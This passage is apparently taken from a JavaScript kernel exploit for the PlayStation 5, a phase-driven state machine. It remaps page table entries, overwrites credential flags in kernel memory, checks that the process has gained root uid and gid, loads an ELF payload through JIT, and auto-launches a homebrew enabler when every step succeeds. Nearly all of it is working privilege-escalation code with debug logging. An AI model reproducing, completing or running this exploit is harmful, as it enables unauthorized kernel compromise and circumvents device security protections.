        sf = p1410U64(b, 0x64); t = p1410U64(b, 0x6c); qa = p1410U64(b, 0x88); ut = p1410U64(b, 0xec);
      }
      const ok = (b && b.length >= 0x1000 && sf === q.flagsPre[0] && t === q.flagsPre[1] && qa === q.flagsPre[2] && ut === q.flagsPre[3]);
      q.pageCopyOk = !!ok;
      if (ok) {
        const np = new Uint8Array(0x1000); np.set(b, 0);
        p1410PutU64(np, 0x64, q.flagsNew[0]);
        p1410PutU64(np, 0x6c, q.flagsNew[1]);
        p1410PutU64(np, 0x88, q.flagsNew[2]);
        p1410PutU64(np, 0xec, q.flagsNew[3]);
        write_buffer(q.sPage, np);
      }
      q.remapRet = [mapRet, restRet, mp1, mp2, xw, yr];
      q.writeRet = [0, 0, 0, 0];
      if (ok) { q.vstep = 'vmid'; q.dynAddr = BigInt.asUintN(64, q.vmspace + 0x1e0n); }
      q.phase = ok ? 'vmid_walk' : 'restore';
      const h64 = (x) => '0x' + BigInt.asUintN(64, x).toString(16).padStart(16, '0');
      p1410Sync('P1410RA', `copyPTEAddr=${h64(q.copyPTEAddr)}|copyLeaf=${h64(q.copyLeafVal)}|copyPhys=${h64(q.copyPhys)}|newPteTest=${h64(q.newPteTest)}|ret=${mapRet},${restRet},${mp1},${mp2},${xw},${yr}|sf=${h64(sf)}|t=${h64(t)}|qa=${h64(qa)}|ut=${h64(ut)}|expSf=${h64(q.flagsPre[0])}|expT=${h64(q.flagsPre[1])}|expQa=${h64(q.flagsPre[2])}|expUt=${h64(q.flagsPre[3])}|copyOk=${ok ? 1 : 0}|phase=${q.phase}|err=${err}`);
      return false;
    }
    if (ph === 'remap_write' || ph === 'thrash_more') {
      const err = p1410ReadErrno(v, q);
      let post = [];
      try {
        const b = read_memory(q.drOut, 32, 'P1410POST');
        post.push(p1410U64(b, 0), p1410U64(b, 8), p1410U64(b, 16), p1410U64(b, 24));
      } catch (e) { post = [0n, 0n, 0n, 0n]; }
      q.flagsPost = post;
      const match = (q.flagsNew.length === 4 && post[0] === q.flagsNew[0] && post[1] === q.flagsNew[1] && post[2] === q.flagsNew[2] && post[3] === q.flagsNew[3]);
      const h64 = (x) => '0x' + BigInt.asUintN(64, x).toString(16).padStart(16, '0');
      if (ph === 'remap_write') {
        const mapRet = rv('rbMap'), mapBig = rv('rbMapBig'), thr = rv('rbThrash'), wrPage = rv('rwR1'), w1 = rv('rwW1');
        q.writeRet = (mapRet === 0 && wrPage === 0x1000 && w1 === 0x1000) ? [0, 0, 0, 0] : [mapRet, wrPage, w1, 1];
        const jitEligible = (q.rootOk && q.curProc !== 0n && q.curProc >= 0xffff800000000000n && q.hitFd >= 0 && q.twentyTwo && !q.jitDone);
        p1410Sync('P1410RB', `pteSAddr=${h64(q.pteSAddr)}|newPteS=${h64(q.newPteS)}|ret=${mapRet},${wrPage},${w1},${mapBig},${thr}|postSf=${h64(post[0])}|postT=${h64(post[1])}|postQa=${h64(post[2])}|postUt=${h64(post[3])}|newSf=${h64(q.flagsNew[0])}|newT=${h64(q.flagsNew[1])}|newQa=${h64(q.flagsNew[2])}|newUt=${h64(q.flagsNew[3])}|match=${match ? 1 : 0}|phase=${match ? (jitEligible ? 'jit_cred' : 'verify') : (q.thrashTries < 3 ? 'thrash_more' : 'verify')}|err=${err}`);
        if (match) q.phase = jitEligible ? 'jit_cred' : 'verify';
        else if (q.thrashTries < 3) { q.thrashTries++; q.phase = 'thrash_more'; }
        else q.phase = 'verify';
      } else {
        const thr = rv('tmThrash');
        const jitEligible = (q.rootOk && q.curProc !== 0n && q.curProc >= 0xffff800000000000n && q.hitFd >= 0 && q.twentyTwo && !q.jitDone);
        p1410Sync('P1410B2', `thr=${thr}|postSf=${h64(post[0])}|postT=${h64(post[1])}|postQa=${h64(post[2])}|postUt=${h64(post[3])}|newSf=${h64(q.flagsNew[0])}|newT=${h64(q.flagsNew[1])}|newQa=${h64(q.flagsNew[2])}|newUt=${h64(q.flagsNew[3])}|match=${match ? 1 : 0}|tries=${q.thrashTries}|err=${err}`);
        if (match) q.phase = jitEligible ? 'jit_cred' : 'verify';
        else if (q.thrashTries < 3) { q.thrashTries++; q.phase = 'thrash_more'; }
        else q.phase = 'verify';
      }
      return false;
    }
    if (ph === 'write') {
      const err = p1410ReadErrno(v, q);
      const r = [rv('wr0'), rv('wr1'), rv('wr2'), rv('wr3')];
      q.writeRet = r;
      q.phase = (q.rootOk && q.curProc !== 0n && q.curProc >= 0xffff800000000000n && q.hitFd >= 0 && q.twentyTwo && !q.jitDone) ? 'jit_cred' : 'verify';
      p1410Sync('P1410M', `ret=${r.join(',')}|alias=${q.dmapAlias.toString(16)}|phase=${q.phase}|err=${err}`);
      return false;
    }
    if (ph === 'read_copypte') {
      const err = p1410ReadErrno(v, q);
      let b = null;
      try { b = read_memory(q.drOut, 16, 'P1410CP'); } catch (e) {}
      const cp = b ? p1410U64(b, 0) : 0n;
      q.copyLeafVal = cp;
      q.copyPhys = cp & 0x000ffffffffff000n;
      q.copyOk = (cp !== 0n && (cp & 1n) !== 0n && q.copyPhys !== 0n);
      const h64 = (x) => '0x' + BigInt.asUintN(64, x).toString(16).padStart(16, '0');
      if (q.copyOk) {
        const flags = q.pteSVal & 0xfff0000000000fffn;
        q.newPteTest = BigInt.asUintN(64, flags | (q.pteSVal & 0x000ffffffffff000n) | 0x4n);
        q.newPteS = BigInt.asUintN(64, flags | q.copyPhys);
        q.phase = 'testwrite';
      } else {
        q.phase = 'restore';
      }
      p1410Sync('P1410CP', `addr=${h64(q.copyPTEAddr)}|leaf=${h64(cp)}|phys=${h64(q.copyPhys)}|ok=${q.copyOk ? 1 : 0}|newPteTest=${h64(q.newPteTest)}|newPteS=${h64(q.newPteS)}|phase=${q.phase}|err=${err}`);
      return false;
    }
    if (ph === 'testwrite') {
      const err = p1410ReadErrno(v, q);
      let val = -1;
      try { const b = read_memory(q.drOut, 4, 'P1410TR'); val = p1410U32(b, 0) >>> 0; } catch (e) {}
      q.testRead = val;
      const ok = (val === 0x11223344);
      q.testOk = ok;
      q.phase = ok ? 'remap_read' : 'restore';
      p1410Sync('P1410T', `testVA=0x${q.testVA.toString(16)}|testAlias=0x${q.testAlias.toString(16)}|leaf=0x${BigInt.asUintN(64,q.testLeafVal).toString(16)}|lvl=${q.testLevel}|addr=0x${BigInt.asUintN(64,q.testLeafAddr).toString(16)}|copyPTEAddr=0x${BigInt.asUintN(64,q.copyPTEAddr).toString(16)}|copyLeaf=0x${BigInt.asUintN(64,q.copyLeafVal).toString(16)}|copyOk=${q.copyOk ? 1 : 0}|read=0x${(val>>>0).toString(16)}|ok=${ok ? 1 : 0}|phase=${q.phase}|err=${err}`);
      return false;
    }
    if (ph === 'probe_fds') {
      const err = p1410ReadErrno(v, q);
      const r = [rv('pfd0'), rv('pfd1'), rv('pfd2'), rv('pfd3')];
      q.probeFdRet = r;
      const h64 = (x) => '0x' + BigInt.asUintN(64, x).toString(16).padStart(16, '0');
      const rw = (x) => ((x & 2n) !== 0n ? 1 : 0);
      const fok = (r[0] === q.wantFake && r[1] === q.wantFake && r[2] === q.wantFake && r[3] === q.wantFake);
      p1410Sync('P1410D', `dmap=${h64(q.dmapBase)}|alias=${h64(q.dmapAlias)}|pteS=${h64(q.pteSVal)}|pteSRW=${rw(q.pteSVal)}|pteSAddr=${h64(q.pteSAddr)}|pteSLvl=${q.pteSLevel}|aliasLeaf=${h64(q.aliasLeafVal)}|aliasRW=${rw(q.aliasLeafVal)}|aliasAddr=${h64(q.aliasLeafAddr)}|aliasLvl=${q.aliasLeafLevel}|ptePageLeaf=${h64(q.ptePageLeafVal)}|ptePageRW=${rw(q.ptePageLeafVal)}|ptePageAddr=${h64(q.ptePageLeafAddr)}|ptePageLvl=${q.ptePageLevel}|pfd=${r.join(',')}|pfdFake=${fok ? 1 : 0}|want=${q.wantFake}|err=${err}`);
      q.phase = 'restore';
      return false;
    }
    if (ph === 'verify' || ph === 'restore') {
      const err = p1410ReadErrno(v, q);
      const uidR = rv('uidR2'), euidR = rv('euidR2'), gidR = rv('gidR2'), egidR = rv('egidR2');
      q.uidR2 = uidR; q.euidR2 = euidR; q.gidR2 = gidR; q.egidR2 = egidR;
      const restoreOk = true;
      q.dbgRootFinal = (q.rootOk && uidR === 0 && euidR === 0 && gidR === 0 && egidR === 0);
      if (ph === 'verify') {
        let post = [];
        try {
          const b = read_memory(q.drOut, 32, 'P1410POST');
          post.push(p1410U64(b, 0), p1410U64(b, 8), p1410U64(b, 16), p1410U64(b, 24));
        } catch (e) { post = [0n, 0n, 0n, 0n]; }
        q.flagsPost = post;
        const match = (q.flagsNew.length === 4 && post[0] === q.flagsNew[0] && post[1] === q.flagsNew[1] && post[2] === q.flagsNew[2] && post[3] === q.flagsNew[3]);
        const wrOk = (q.writeRet.length === 4 && q.writeRet.every((x) => x === 0));
        q.verifyOk = match && wrOk;
        const h64 = (x) => '0x' + BigInt.asUintN(64, x).toString(16).padStart(16, '0');
        p1410Sync('P1410K', `alias=${h64(q.dmapAlias)}|postSf=${h64(post[0])}|postT=${h64(post[1])}|postQa=${h64(post[2])}|postUt=${h64(post[3])}|newSf=${h64(q.flagsNew[0])}|newT=${h64(q.flagsNew[1])}|newQa=${h64(q.flagsNew[2])}|newUt=${h64(q.flagsNew[3])}|readMatch=${match ? 1 : 0}|wrRet=${q.writeRet.join(',')}|restore=skip|restoreOk=1|uidR=${uidR}|euidR=${euidR}|gidR=${gidR}|egidR=${egidR}|rootFinal=${q.dbgRootFinal ? 1 : 0}|verifyOk=${q.verifyOk ? 1 : 0}|err=${err}`);
      } else {
        p1410Sync('P1410R', `alias=${q.dmapAlias.toString(16)}|restore=skip|restoreOk=1|uidR=${uidR}|euidR=${euidR}|gidR=${gidR}|egidR=${egidR}|rootFinal=${q.dbgRootFinal ? 1 : 0}|err=${err}`);
      }
      q.phase = 'restore_targets'; q.restoreIdx = 0;
      return false;
    }
    if (ph === 'cleanup') {
      if (q.cleanupN > 0) q.cleanupCur = q.cleanupStartUsed + q.cleanupN;
      const err = p1410ReadErrno(v, q);
      if (R === P1410_ROUNDS - 1) {
        p1410Sync('P1410$', `leak=${q.leak}|slide=0x${q.slide.toString(16)}|ready=${q.exploitReady ? 1 : 0}|hit=${q.hitFd}|rootOk=${q.rootOk ? 1 : 0}|pid=${q.pid}|dmap=0x${q.dmapBase.toString(16)}|alias=0x${q.dmapAlias.toString(16)}|pageOk=${q.pageOk ? 1 : 0}|aliasOk=${q.aliasOk ? 1 : 0}|verifyOk=${q.verifyOk ? 1 : 0}|rootFinal=${q.dbgRootFinal ? 1 : 0}|cleanup=${q.cleanupCur}|rangeEnd=${q.cleanupEnd}|testOk=${q.testOk ? 1 : 0}|copyOk=${q.pageCopyOk ? 1 : 0}|gpuDirect=${q.gpuDirectOk ? 1 : 0}|jitBits=${q.jitBitsOk ? 1 : 0}|jxOk=${q.jxOk ? 1 : 0}|jxEax=0x${(q.jxEax >>> 0).toString(16)}|elfOk=${q.elfOk ? 1 : 0}|elfLoads=${q.elfLoads}|elfRela=${q.elfRela}|elfSym=${q.elfSym}|elfUnres=${q.elfUnresolved}|chunksOk=${q.jxChunksOk}|imageOk=${q.jxImageOk ? 1 : 0}|stubOk=${q.stubOk ? 1 : 0}|entryOut=${q.entryOut}|entryOk=${q.jxEntryOk ? 1 : 0}|kpM=${q.kpMaster}|kpV=${q.kpVictim}|kpP=${q.kpPipe0},${q.kpPipe1}|kpipe=0x${q.kpPipeFile.toString(16)}|kdata=0x${q.kpKdata.toString(16)}|phase=${q.phase}|err=${err}`);
        const okAll = !!(q.exploitReady && q.verifyOk && q.dbgRootFinal && q.jxOk);
        globalThis.PS5_PROBE_SUCCESS = okAll;
        globalThis.PS5_PROBE_KIND = 'P1410';
        if (okAll && globalThis.INKJET_UI !== true && globalThis.HEN_AUTO_LOAD !== false) {
          try { p1410HenAutoload(); } catch (e) {}
        }
        return true;
      }
      return false;
    }
    return false;
  }
  return false;
}
